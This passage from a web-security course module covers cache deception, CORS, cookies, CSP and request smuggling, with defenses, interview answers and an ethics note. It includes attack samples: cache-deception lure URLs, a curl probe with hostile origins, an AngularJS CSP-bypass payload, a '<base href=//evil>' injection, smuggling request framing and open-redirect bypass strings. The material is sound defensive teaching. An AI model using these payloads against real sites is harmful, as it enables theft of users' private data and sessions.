**Defenses:** don't use unkeyed inputs (strip `X-Forwarded-*` at the edge, or set them yourself), add anything you *do* use to the key (`Vary`, CDN cache-key config), cache only truly static responses, and run a cache-key/parameter differ in CI.

### 10.2 Cache deception (victim → attacker)
The attacker gets a *victim's* private response stored under a URL the attacker can then request. Omer Gil, "Web Cache Deception Attack" (Black Hat USA 2017). Modern delimiter and normalization variants are in Mirheidari et al., USENIX Security 2020, and Martin Doyhenard's "Gotta cache 'em all" (2024).

```
1) lure victim:  https://site/account/x.css    (or /account;x.css, /account%23x.css, /account%2f..%2fx.css)
2) CDN rule:     "*.css is static → cache for everyone, key = path"
3) origin:       "/account/<anything>" → private account page, no Cache-Control
4) attacker:     GET /account/x.css → HIT → victim's page
```

**Vulnerable** (origin, from Lab 2)
```python
if route.startswith("/account"):        # prefix routing
    return self.send(200, private_html)  # no Cache-Control
```
**Vulnerable** (cache)
```python
cacheable = path.endswith(STATIC_EXT)    # URL shape decides
CACHE[self.path] = response              # ignores Cache-Control, Set-Cookie, Vary
```
**Patched** (both tiers; defense in depth)
```python
# origin
if route == "/account": ... send(200, html, headers=[("Cache-Control","no-store, private")])
# cache
if status != 200 or "set-cookie" in h: return 0
if {"private","no-store","no-cache"} & cc.keys() or "public" not in cc: return 0
if ext in EXT_TYPES and not content_type.startswith(EXT_TYPES[ext]): return 0
```
**Why the patch works:** each layer independently refuses the bad combination. The origin never answers a static-looking URL with private content, and says `no-store` for all private content anyway. The cache refuses anything not explicitly `public`, anything that sets a cookie, and any content-type/extension mismatch.
**What it does not cover:** poisoning through unkeyed headers; private data sent with `public` by mistake; caches that ignore headers by configuration ("Cache Everything" rules). Review CDN rules as code.

**How to detect it in production:** CDN logs with `cache=HIT` for paths under authenticated route prefixes; responses with `Content-Type: text/html` cached under static extensions; synthetic probes (see Lab 2 LAB.md).

---

---

## 11. Putting it together: auditing one response like an attacker

Here is a real-looking response from an API endpoint. Read it the way you would in a review, top to bottom.

```
HTTP/1.1 200 OK
Server: nginx/1.18.0                                   (1)
Content-Type: application/json                         (2)
Access-Control-Allow-Origin: https://partner.example.com.attacker.io   (3)
Access-Control-Allow-Credentials: true
Cache-Control: public, max-age=300                     (4)
Set-Cookie: sid=91f...; Domain=example.com; Path=/      (5)
Content-Security-Policy: script-src 'self' 'unsafe-inline' https://cdn.jsdelivr.net   (6)
X-Frame-Options: SAMEORIGIN

{"user":"alice","email":"alice@example.com","api_token":"tok_..."}
```

| # | Observation | Consequence | Fix |
|---|---|---|---|
| 1 | Version banner | Minor: fingerprinting for known CVEs (e.g. old nginx with smuggling-relevant bugs) | Hide versions; more importantly, patch |
| 2 | No `X-Content-Type-Options: nosniff` | JSON could be sniffed/embedded; ORB has less to work with | Add `nosniff` everywhere |
| 3 | ACAO echoes an attacker-looking origin with credentials | The server reflects, or uses a broken prefix/regex check. Any site can read `api_token` | Exact-match allowlist + `Vary: Origin` |
| 4 | `public, max-age=300` on a personalised response | Shared caches may store alice's token and serve it to the next requester | `Cache-Control: no-store, private` |
| 5 | `Domain=example.com`, no `Secure`/`HttpOnly`/`SameSite` | Cookie sent to every subdomain and over http, readable by JS, Lax-by-default only | `__Host-sid=...; Path=/; Secure; HttpOnly; SameSite=Lax` |
| 6 | CSP with `'unsafe-inline'` and a public CDN | CSP provides ~no XSS protection; jsDelivr serves arbitrary npm/GitHub files | Nonce + `strict-dynamic` + `object-src 'none'` + `base-uri 'none'` |
| — | Token in a JSON body at all | Anything that can read this response (XSS, CORS bug, cache) gets a long-lived credential | Don't return secrets you don't need to; short-lived, scoped tokens |

A quick command-line habit for this kind of review:
```bash
# probe CORS with hostile origins
for o in https://evil.example null https://app.example.com.evil.example; do
  printf '%-45s ' "$o"; curl -s -o /dev/null -D - -H "Origin: $o" https://target/api/me | grep -i '^access-control-allow-origin' || echo '(none)'
done
# check caching and cookie attributes
curl -sI https://target/account | grep -Ei 'cache-control|set-cookie|vary|content-security-policy'
```

> **In production:** Encode these checks as an automated "header contract" test in CI (Module 12). Every route, including 4xx/5xx and redirects, should be checked for `nosniff`, a correct `Cache-Control`, cookie attributes and the absence of reflected CORS. Headers regress silently when someone adds a new framework or proxy.

### Worked differential: why `Vary` matters for CORS
```
t0  GET /api/config   Origin: https://app.example    → 200, ACAO: https://app.example   (cached, no Vary)
t1  GET /api/config   Origin: https://admin.example  → served from cache: ACAO: https://app.example
                                                        → admin.example's fetch FAILS (availability bug)
t0' attacker: GET /api/config  Origin: https://evil.example (reflective policy) → ACAO: evil (cached)
t1' victim on app.example                             → ACAO mismatch → app broken; or, for public data,
                                                        evil.example keeps reading a cached response
```
`Vary: Origin` makes the cache store one variant per Origin value, so each requester gets headers computed for them.


## Defense-in-depth summary

| Control | Layer | Stops | Does NOT stop |
|---|---|---|---|
| Exact-match CORS allowlist + `Vary: Origin` | App / API gateway | Cross-origin reads of credentialed responses | CSRF (writes); XSS on an allowlisted origin; non-browser clients |
| `SameSite=Lax/Strict` cookies | Browser | Most CSRF, some XS-Leaks, cross-site credentialed fetches | Same-site attackers (sibling subdomains); state-changing GETs (Lax) |
| `__Host-` cookie prefix | Browser | Cookie tossing / fixation from subdomains and http | XSS on the host |
| `HttpOnly` | Browser | Cookie theft via XSS | XSS acting as the user |
| HSTS (+ preload) | Browser | SSL stripping, cookie leakage over http | First visit without preload; compromised CA |
| Strict CSP (nonce + `strict-dynamic`) | Browser | Execution of most injected scripts | HTML injection/phishing, dangling markup, script gadgets, DOM XSS sinks in trusted code |
| `frame-ancestors` / XFO | Browser | Clickjacking | — |
| COOP / COEP / CORP | Browser + process model | Cross-window attacks, Spectre-style reads, XS-Leaks | Bugs inside your own origin |
| Fetch Metadata resource isolation | App middleware | CSRF, XSSI, many XS-Leaks, cross-site subresource abuse | Same-site attackers; old browsers (fail-open) |
| Strict HTTP framing / H2 end-to-end | Proxy + app | Request smuggling | App logic bugs |
| Origin `Cache-Control: no-store, private` | App | Cache deception, back/forward-cache leaks | Unkeyed-input poisoning |
| Cache obeys `Cache-Control`, keys on all inputs | CDN | Deception and poisoning | Origin that marks private data `public` |
| Parse-once URL validation | App | Allowlist bypass via parser differentials | Differentials between your parser and the browser's |

## Common mistakes engineers make
1. **"Fixing the CORS error"** by reflecting `Origin` with credentials, or adding `null` "for local testing" and shipping it.
2. **Thinking CORS protects the server.** CORS only restricts what *browsers* let *pages* read. `curl` ignores it. Authentication and authorization still need to happen server-side.
3. **Confusing site and origin.** Assuming `SameSite` defends against `evil.bank.example`. It does not; that is same-site.
4. **Using `Domain=` on session cookies** "so it works on all subdomains", which makes every subdomain (marketing CMS, status page, forgotten staging) part of the session's trust boundary.
5. **A CSP with `'unsafe-inline'`** or a long CDN allowlist, then claiming XSS is "mitigated".
6. **Static or reused CSP nonces** (rendered once and cached by a CDN).
7. **Validating URLs with string operations** (`startswith`, regex) instead of parsing.
8. **State-changing GET endpoints** (`/logout`, `/approve?id=`), which `SameSite=Lax` does not protect.
9. **Letting the CDN decide cacheability by file extension** without origin `Cache-Control` headers.
10. **Trusting `X-Forwarded-Host`/`X-Forwarded-For`** from the internet to build URLs or rate-limit.
11. **Custom reverse proxies** that pass both `Content-Length` and `Transfer-Encoding` through.
12. **Sending security headers only on HTML pages** while JSON APIs, error pages and redirects ship without `nosniff`, `Cache-Control` or CORP.

## Labs

| Lab | What you do | Difficulty | Time |
|---|---|---|---|
| [06.1 CORS reflected origin](labs/cors-reflected-origin/LAB.md) | Steal an API key cross-origin (including from `Origin: null`); patch with exact allowlist + `Vary`; browser enforcement simulated in Python | ★★☆☆☆ | 45–60 min |
| [06.2 Web cache deception](labs/web-cache-deception/LAB.md) | Get a victim's private page cached by a toy CDN and read it anonymously; patch origin routing, `Cache-Control`, and the cache | ★★★☆☆ | 60–90 min |

Run all of them: `make test-labs M=06`.

## Interview questions

<details><summary>1. Define "origin" and "site". Give an example of two URLs that are same-site but cross-origin, and explain why the difference matters.</summary>

An origin is the triple (scheme, host, port). A site is the scheme plus the registrable domain (eTLD+1, from the Public Suffix List). `https://app.bank.example` and `https://blog.bank.example` are cross-origin (different hosts) but same-site (both `bank.example`). It matters because SOP and CORS use *origin*, while `SameSite` cookies and Fetch Metadata's `same-site` use *site*. An attacker with XSS or a subdomain takeover on `blog.bank.example` is "same-site", so `SameSite=Strict` cookies for `app.bank.example` are still sent with their requests. SameSite therefore does not protect you from your own subdomains.
</details>

<details><summary>2. What exactly does the Same-Origin Policy prevent, and what does it allow?</summary>

It prevents a script from *reading* cross-origin data: response bodies of fetch/XHR (unless CORS allows), the DOM of cross-origin frames, and cross-origin storage. It allows cross-origin *writes*: navigations, form submissions, and requests triggered by `<img>`/`<script>`. It also allows cross-origin *embedding*: executing a cross-origin script, rendering an image, framing a page (unless `frame-ancestors`/XFO forbid it). The write gap leads to CSRF. The embed gap leads to XSSI/JSONP leaks and clickjacking. Some cross-origin window properties are accessible (`location` for writing, `postMessage`, `length`, `closed`), which is the basis for several XS-Leaks.
</details>

<details><summary>3. Why can't Access-Control-Allow-Origin: * be used with credentials, and what goes wrong when developers work around it?</summary>

The Fetch spec forbids `*` with credentials so that a wildcard can only expose public, non-personalised data. If it were allowed, any website could read any logged-in user's data from that API. Developers who need credentialed cross-origin calls hit a console error and work around it by reflecting the request's `Origin` header back with `Access-Control-Allow-Credentials: true`. That is strictly worse than the forbidden wildcard: it lets every origin, including `null` from sandboxed iframes, read authenticated responses. The fix is an exact-match allowlist plus `Vary: Origin`.
</details>

<details><summary>4. Walk me through a CORS preflight. Which requests trigger one and what does the server need to return?</summary>

A preflight is triggered by any request that is not "simple": a method other than GET/HEAD/POST, a non-safelisted header (e.g. `Authorization`, `X-Requested-With`), or a Content-Type other than urlencoded, multipart or text/plain (so JSON bodies trigger it). The browser first sends `OPTIONS` with `Origin`, `Access-Control-Request-Method` and `Access-Control-Request-Headers`, without cookies. The server must reply 2xx with a matching ACAO (and `ACAC: true` if the real request will carry credentials), `Access-Control-Allow-Methods` including the method, and `Access-Control-Allow-Headers` including each requested header. `Max-Age` caches the result. Only then is the real request sent, and its response goes through the CORS check again. Security implication: a preflight is the one case where CORS does stop a request from being *sent*. That is why "JSON-only + require `Content-Type: application/json`" is a partial CSRF defense, though a fragile one.
</details>

<details><summary>5. A team says "our API uses JWTs in the Authorization header, so we don't need to worry about CORS or CSRF". Evaluate.</summary>

Mostly right about CSRF: browsers don't attach `Authorization` automatically, so a cross-site form can't send the token. But check three things. (1) Does the API *also* accept a session cookie (common with BFF patterns or legacy endpoints)? Then CSRF and CORS matter again. (2) Where is the token stored? In `localStorage` it is readable by any XSS on the origin, and a permissive CORS policy plus XSS on any allowlisted origin can pivot. (3) A reflected-origin CORS policy still lets other origins call the API *if* they hold a token, for example a token leaked through Referer or logs. So: low CSRF risk, but CORS hygiene and token storage still matter.
</details>

<details><summary>6. Explain SameSite=Lax precisely. What does it not protect against?</summary>

With Lax, the cookie is sent on same-site requests and on cross-site *top-level navigations* using a safe method (GET/HEAD), e.g. clicking a link. It is withheld on cross-site subresource requests (img, iframe, fetch) and cross-site POSTs. Chromium applies Lax by default to cookies with no SameSite attribute, with a temporary "Lax+POST" exception that sends such cookies on top-level POSTs within 2 minutes of being set. It does not protect: state-changing GET endpoints; attacks from same-site origins (sibling subdomains); cookies explicitly set `SameSite=None`; and client-side open redirect or gadget chains that turn a cross-site request into a same-site one. It is a strong default, not a replacement for CSRF tokens on sensitive actions.
</details>

<details><summary>7. What do the __Host- and __Secure- cookie prefixes guarantee?</summary>

They are enforced by the browser at *set* time. `__Secure-` requires that the cookie was set with the `Secure` attribute from a secure origin. `__Host-` additionally requires `Path=/` and *no* `Domain` attribute, so the cookie is host-only. This defeats cookie tossing: a sibling subdomain (or an http MITM) cannot inject a cookie named `__Host-sid` that your host will receive, so session fixation and login CSRF through injected cookies are blocked. It does not protect against XSS on the host itself.
</details>

<details><summary>8. Design a CSP for a server-rendered app that loads Google Analytics and a bundler-split React app. Explain each directive.</summary>

`script-src 'nonce-{random}' 'strict-dynamic' https: 'unsafe-inline'; object-src 'none'; base-uri 'none'; frame-ancestors 'self'; report-to csp`. The per-response nonce goes on every `<script>` the server emits, including the GA loader. `'strict-dynamic'` lets those trusted scripts load further chunks and GA's own scripts without a host allowlist. `'unsafe-inline'` is ignored when a nonce is present (CSP2) and `https:` is ignored when `'strict-dynamic'` is present (CSP3); they are fallbacks so old browsers don't break. `object-src 'none'` blocks plugins. `base-uri 'none'` prevents `<base>` hijacking of relative URLs. `frame-ancestors` handles clickjacking. Roll out in Report-Only first, then enforce, and consider Trusted Types (`require-trusted-types-for 'script'`) to address DOM XSS sinks. Avoid host allowlists: research shows most allowlist policies are bypassable through JSONP or Angular on allowlisted hosts.
</details>

<details><summary>9. Name three ways to bypass a CSP of the form `script-src 'self' https://cdnjs.cloudflare.com`.</summary>

(1) Load an old AngularJS from cdnjs and use a client-side template injection: `<script src=https://cdnjs.cloudflare.com/ajax/libs/angular.js/1.6.0/angular.min.js></script><div ng-app ng-csp>{{$eval.constructor('alert(1)')()}}</div>`. (2) Find a JSONP or user-controlled-JS endpoint on 'self' (`/api?callback=alert(1)//`) or an upload path serving user files as JS. (3) If `base-uri` is missing, inject `<base href=//evil>` so relative script URLs load from the attacker. Others: script gadgets in libraries already on the page, `'unsafe-inline'` if present, or dangling-markup exfiltration that needs no script at all.
</details>

<details><summary>10. Explain CL.TE request smuggling at the byte level and how to prevent it.</summary>

The front-end frames the request by `Content-Length`; the back-end by `Transfer-Encoding: chunked`. The attacker sends CL covering the whole body, where the body is `0\r\n\r\n` followed by a partial request such as `GET /admin HTTP/1.1\r\nX: x`. The front-end forwards everything. The back-end reads the zero-length chunk, ends the request, and treats the remainder as the beginning of the next request on that pooled connection. The next user's request is appended to it, so the attacker's prefix runs with the victim's headers and cookies, or bypasses front-end ACLs. Prevention: HTTP/2 end-to-end; reject requests with both CL and TE, duplicate CL, or obfuscated TE at both tiers (RFC 9112 says a server *ought to* treat CL+TE as an error and must not forward both); close connections on framing errors; keep proxies patched; avoid custom HTTP parsers.
</details>

<details><summary>11. What is the difference between web cache poisoning and web cache deception?</summary>

Both exploit a mismatch between the cache key and the inputs that shape the response. In poisoning the attacker makes the cache store a *malicious* response (through an unkeyed header like `X-Forwarded-Host` that the app reflects), and that response is served to *many victims*. Direction: attacker → users. In deception the attacker makes the cache store a *victim's private* response under a URL the attacker can request (`/account/x.css`), then reads it. Direction: victim → attacker. Poisoning is fixed by keying on, or stripping, every input that affects the response. Deception is fixed by strict routing, `Cache-Control: no-store, private` on personalised content, and caches that honour origin headers and check content-type.
</details>

<details><summary>12. What is Site Isolation and why did Spectre make it necessary?</summary>

Site Isolation puts each site, including cross-site iframes, in its own sandboxed renderer process. The privileged browser process restricts each renderer to its own site's cookies and storage. Before Spectre, SOP was enforced by checks inside a shared renderer, so a cross-site iframe's data could live in the same address space as attacker JS. Spectre showed that JS can read arbitrary memory in its own process through speculative execution and cache-timing side channels, so in-process checks stopped being a boundary. Defenses since then: process-per-site, CORB/ORB to keep sensitive cross-origin responses out of the attacker's process, CORP for opt-out, reduced timer precision, and COOP+COEP "cross-origin isolation" as the price of SharedArrayBuffer.
</details>

<details><summary>13. A redirect allowlist checks `url.startswith("https://app.example.com")`. Break it, then fix it.</summary>

Breaks: `https://app.example.com.evil.net/`, `https://app.example.com@evil.net/` (userinfo), and, depending on the downstream parser, `https://app.example.com\@evil.net`. Fix: parse with the same URL parser the redirect uses; require `scheme == "https"`; check `hostname` against an exact set; reject userinfo, backslashes and control characters; for relative redirects require a leading single `/` not followed by `/` or `\`. Better still, redirect to an *identifier* (`?next=orders`) mapped server-side to a path, so no user-controlled URL is ever emitted.
</details>

<details><summary>14. What do Fetch Metadata headers give you, and how would you use them?</summary>

Browsers attach `Sec-Fetch-Site` (same-origin/same-site/cross-site/none), `Sec-Fetch-Mode` (navigate/cors/no-cors/...), `Sec-Fetch-Dest` (document/image/script/...) and `Sec-Fetch-User`. They are forbidden headers, so page JS can't forge them. A server-side Resource Isolation Policy rejects cross-site requests except simple top-level navigations. That blocks CSRF, XSSI and many XS-Leaks at the edge in a few lines, with no tokens. It fails open for old browsers that don't send the headers, so combine it with SameSite cookies and CSRF tokens on sensitive actions.
</details>

<details><summary>15. Why is `X-Content-Type-Options: nosniff` still important?</summary>

Without it, browsers may sniff content and execute a response as script or render it as HTML even when the server labelled it `text/plain` or `application/json`. A user-uploaded file then becomes stored XSS, or a JSON response becomes a script for XSSI. `nosniff` forces the declared type to be respected for scripts and styles. It also helps CORB/ORB classify responses so they can be kept out of cross-origin renderers. It costs nothing, so send it on every response.
</details>

<details><summary>16. You find `Access-Control-Allow-Origin: https://*.example.com` in a config. What happens?</summary>

Nothing useful. ACAO doesn't support wildcards inside an origin, so the browser compares the literal string `https://*.example.com` with the page's origin, never matches, and blocks. Engineers who see that fail usually "fix" it in code with `origin.endswith(".example.com")` and reflection. That trusts every subdomain, so XSS or a takeover on any of them is enough. Good answer: enumerate exact origins, or if you must trust subdomains, use a strict anchored regex and keep an inventory of every subdomain as part of the trusted base.
</details>

## Further reading
- RFC 9110 (HTTP Semantics), RFC 9111 (HTTP Caching), RFC 9112 (HTTP/1.1 message framing, §6 on CL/TE), RFC 9113 (HTTP/2).
- WHATWG Fetch Standard: CORS protocol, CORS check, CORS-preflight fetch: https://fetch.spec.whatwg.org/
- WHATWG URL Standard: https://url.spec.whatwg.org/ and RFC 3986.
- RFC 6265 and draft-ietf-httpbis-rfc6265bis (cookies, SameSite, prefixes).
- W3C Content Security Policy Level 3; W3C Trusted Types.
- Weichselbaum, Spagnuolo, Lekies, Janc, "CSP Is Dead, Long Live CSP!", ACM CCS 2016.
- Lekies et al., "Code-Reuse Attacks for the Web: Breaking XSS Mitigations via Script Gadgets", ACM CCS 2017.
- Reis, Moshchuk, Oskov, "Site Isolation: Process Separation for Web Sites within the Browser", USENIX Security 2019.
- Kocher et al., "Spectre Attacks: Exploiting Speculative Execution", IEEE S&P 2019.
- James Kettle (PortSwigger Research): "HTTP Desync Attacks" (2019), "HTTP/2: The Sequel is Always Worse" (2021), "Practical Web Cache Poisoning" (2018).
- Omer Gil, "Web Cache Deception Attack", Black Hat USA 2017; Mirheidari et al., "Cached and Confused", USENIX Security 2020.
- Orange Tsai, "A New Era of SSRF: Exploiting URL Parser in Trending Programming Languages", Black Hat USA 2017.
- PortSwigger Web Security Academy (free labs on CORS, smuggling, cache poisoning): https://portswigger.net/web-security
- XS-Leaks wiki: https://xsleaks.dev/ ; web.dev articles on Fetch Metadata, COOP/COEP.

## Ethics & legal note
Everything in this module is for systems you own or are explicitly authorized to test. All labs bind to `127.0.0.1`. Request smuggling and cache poisoning are especially dangerous to test on live systems: a single probe can corrupt or poison responses for **other, real users**, which can turn an authorized test into an incident. Use bug bounty programs that explicitly allow these classes, follow their rules (many forbid cache poisoning of production), and prefer timing-based or self-only detection techniques. Unauthorized testing is illegal in most jurisdictions (CFAA in the US, Computer Misuse Act in the UK, and equivalents elsewhere).
